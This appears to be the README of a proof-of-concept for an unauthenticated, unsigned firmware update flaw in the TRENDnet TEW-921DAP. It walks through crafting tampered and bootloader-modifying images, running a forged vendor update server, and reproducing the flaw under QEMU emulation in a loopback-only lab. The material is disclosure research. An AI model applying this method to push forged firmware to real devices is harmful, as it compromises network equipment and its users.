# PoC — TRENDnet TEW-921DAP 2.17B02 (B14-17): unauthenticated, unsigned firmware update

Laboratory reproduction only. Every script receives the untrusted firmware data as an argument and is run
with `python3 -I`; nothing was run against a real device or a real network host. The emulated device
never has outbound network access: the only peer it can talk to is the forged update server on the
host loopback (inside a loopback-only network namespace).

## Files

| File | Purpose |
|---|---|
| `craft_images.py` | Builds the attacker images from the vendor image (no key, no secret needed) |
| `emu/fake_autofw_server.py` | Forged `www.trendnet.com/autofw/...` server: plain HTTPS with a self-signed certificate, request log |
| `emu/build_initramfs.py` | Packs the unmodified vendor rootfs (+ `/lab` helpers) into an uncompressed newc initramfs |
| `emu/early.sh` | Kernel `rdinit`: starts `poc.sh`, then `exec /init` (vendor init, untouched) |
| `emu/poc.sh` | Guest-side PoC (vendor `sysupgrade --test`, `autofw remote check/get_fw`, `autofw upgrade_fw`) |
| `emu/hook_sysupgrade.sh` | Instrumentation for step 7c only: logs the argv `autofw` passes, runs the vendor `sysupgrade --test` |
| `emu/run_vm.py` | Boots `qemu-system-aarch64 -M virt -cpu cortex-a57 -accel tcg`, starts the server, archives logs |
| `emu/run_all.sh` | Forged metadata + self-signed cert + initramfs + VM (`full` = image check, `autofw` = update channel) |
| `emu/run_in_netns.sh` | Runs `run_all.sh autofw` inside `unshare -Urn` (network namespace with loopback only) |
| `emu/prep_extract.sh` | Preparation: read-only unpack of the vendor zip into `_work/` (`rootfs/`, `wifi_fw/`, `images/official.bin`) |
| `emu/prep_fetch.sh` | Preparation: downloads the generic kernel and the static BusyBox (sha256-checked) into `_work/dl/` |

## 1. Craft the images

```sh
7z x -o"$WORK/archive" 'FW_TEW-921DAP_v1(2.17B02).zip'          # -> TEW921DAP_FW2.17B02.bin
sha256sum "$WORK/archive/TEW921DAP_FW2.17B02.bin"               # 0501f164...f29b
python3 -I craft_images.py "$WORK/archive/TEW921DAP_FW2.17B02.bin" "$WORK/images"
```

Outputs in `$WORK/images`: `fit_structure.txt` (FIT listing), `evil_fit.bin` (vendor image plus an extra
image node `u-boot-poc` → flashed to `0:APPSBL`), `tampered.bin` / `tampered_nocrc.bin` (64 KiB of the
rootfs payload replaced, CRC32 recomputed / left stale) and `badhwid.bin` (one trailer character changed).

## 2. Level 2 — vendor binaries under qemu-user (seconds)

```sh
qemu-aarch64 -L "$WORK/rootfs" "$WORK/rootfs/usr/bin/dumpimage" -l "$WORK/images/evil_fit.bin"
qemu-aarch64 -L "$WORK/rootfs" "$WORK/rootfs/usr/bin/dumpimage" -c "$WORK/images/official.bin"
python3 -I emu/fake_autofw_server.py "$WORK/www" cert.pem key.pem server.log 18443 &      # needs emu/run_all.sh once for cert/www
qemu-aarch64 -L "$WORK/rootfs" "$WORK/rootfs/usr/bin/wget-ssl" --no-check-certificate -T 10 -t 1 \
    -O /dev/stdout https://127.0.0.1:18443/autofw/TEW-921DAP/V1/firmware-info.txt
```
Captured output: `../emulation_evidence/poc_qemu_user.txt`.

## 3. Full-system emulation (AArch64, TCG; about 3-5 min per boot)

Preparation (`$WORK` = `report_dir/_work`, helper files only; the vendor tree stays unmodified):

```sh
bash emu/prep_extract.sh     # 7z + ubireader + unsquashfs: _work/rootfs (ubi_rootfs volume), _work/wifi_fw, _work/images/official.bin
python3 -I craft_images.py "$WORK/archive/TEW921DAP_FW2.17B02.bin" "$WORK/images"      # step 1 above
bash emu/prep_fetch.sh       # _work/dl/openwrt-22.03.7-armvirt-64-Image (sha256 a932a389…451bdf), _work/dl/bb/bin/busybox
```

The UBI image starts at file offset 2136 (0x858) and is 260 x 128 KiB long (volumes `ubi_rootfs`, `wifi_fw`).
The emulated board has no NAND, so the vendor rootfs is used as an initramfs RAM root with a generic OpenWrt 22.03.7
armvirt/64 kernel (<https://downloads.openwrt.org/releases/22.03.7/targets/armvirt/64/>); the static BusyBox
(Debian `busybox-static_1.35.0-4+deb12u1+b1_arm64.deb`) is only the shell for the observer script.

Run (one VM at a time; logs land in `<out>`: `guest.log`, `server.log`, `console.log`, `qemu.cmd`, `run.json`):

```sh
bash emu/run_all.sh       "$WORK" "$OUT/full"   full     # steps [1]-[6]: sysupgrade --test, slirp restrict=on
bash emu/run_in_netns.sh  "$WORK" "$OUT/autofw" autofw   # steps [7]-[8]: autofw channel, restrict=off in a netns
```

`poc.sh` ends with an **uninstrumented** `autofw upgrade_fw`, i.e. the vendor `/sbin/sysupgrade` on the
attacker image. On the emulated board there is no NAND, so the flash stage cannot write anything (it stops at
`cannot find ubi mtd partition rootfs` and reboots); what gets recorded is the vendor updater accepting the image
and entering that stage.

Captured output of the runs used in the report: `../emulation_evidence/poc_run1/` (image check, steps [1]-[6]),
`../emulation_evidence/poc_run4_autofw/` (auto-update channel, steps [7]-[8], run inside the network namespace),
`../emulation_evidence/poc_run2_restrict_drop/` (same PoC with the default slirp `restrict=on`: the guest cannot
reach the server, harness limitation) and `../emulation_evidence/poc_qemu_user.txt` (Level 2).
